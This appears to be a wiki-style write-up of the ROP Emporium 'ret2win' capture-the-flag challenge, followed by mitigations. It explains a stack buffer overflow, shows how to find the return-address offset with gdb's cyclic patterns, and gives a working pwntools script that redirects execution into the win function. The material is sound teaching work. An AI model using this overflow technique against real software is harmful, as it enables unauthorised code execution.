# ret2win

> Overflow a stack buffer to overwrite the saved return address with the address of a "win" function that exists in the binary but is never legitimately called.

## Mechanism

!!! note
    `ret2win` is the canonical introductory ROP-Emporium challenge. The binary
    ships with a function (conventionally named `ret2win`) that opens and prints
    a flag file, but **no control-flow path ever calls it**. The invariant: a
    function's `ret` instruction blindly pops the top of the stack into `rip`. If
    a `read`/`gets`/`fread` writes past the end of a local buffer, it overwrites
    the saved return address that sits just above the buffer and saved `rbp`.
    Replacing that saved return address with `&ret2win` redirects execution into
    the win function the moment the vulnerable function returns. No code is
    injected (NX-safe) — you reuse code already present in the image.

The only quantity you must recover is the **offset**: the distance in bytes from
the start of your input to the saved return address. Everything else is a single
8-byte (or 4-byte) pointer.

## Walkthrough

ROP-Emporium notes the typical offsets: **40 bytes** of padding to reach the
saved return address on x86-64, **44 bytes** on x86, and ~36 bytes on ARMv5/MIPS.

**1. Find the win function's address** with `objdump`:

```bash
objdump -d ret2win | grep -A1 '<ret2win>:'
# 0000000000400756 <ret2win>:
#   400756:  push   rbp
```

**2. Confirm the offset** with a cyclic pattern in gdb (pwndbg/peda):

```bash
gdb ./ret2win
pwndbg> cyclic 60
aaaabaaacaaadaaaeaaaf...
pwndbg> run    # paste the pattern at the prompt
# Program received signal SIGSEGV
pwndbg> cyclic -l faaa     # the 4 bytes now in rsp / control of rip
40
```

A quick-and-dirty alternative from the challenge page: clear the kernel ring
buffer with `sudo dmesg -C`, send `40` characters followed by `5` capital `X`s,
then check `dmesg` — the faulting address will contain `0x...5858585858`,
confirming the return address starts at offset 40.

**3. Build the exploit** with pwntools:

```python
from pwn import *

elf = ELF('./ret2win')
io  = process('./ret2win')

payload  = b'A' * 40                 # padding to saved RIP
payload += p64(elf.sym['ret2win'])   # overwrite saved return address

io.sendline(payload)
io.interactive()                     # ret2win() prints the flag
```

??? example "Expected output"
    ```
    Thank you! Here's your flag:
    ROPE{a_placeholder_32byte_flag!}
    ```

!!! warning
    On x86-64 the `ret2win` function may `push rbp` / use `movaps` against the
    stack; if it crashes inside (a `movaps` alignment fault), prepend a single
    `ret` gadget to realign `rsp` to a 16-byte boundary before the call.

## Mitigation

- A **stack canary** placed between the buffer and the saved return address
  detects the overwrite at function epilogue and aborts before `ret`.
- Compiling without an unreferenced win function (dead-code elimination) removes
  the target — `ret2win` is fundamentally a teaching artifact.
- General stack-overflow hardening applies: see
  [stack-buffer-overflow](stack-buffer-overflow.md) for the root cause and
  [ASLR](../mitigation/address-space-layout-randomization.md) (which `ret2win`
  binaries disable by being non-PIE so the win address is static).

## References

- [ROP Emporium — ret2win challenge](https://ropemporium.com/challenge/ret2win.html)
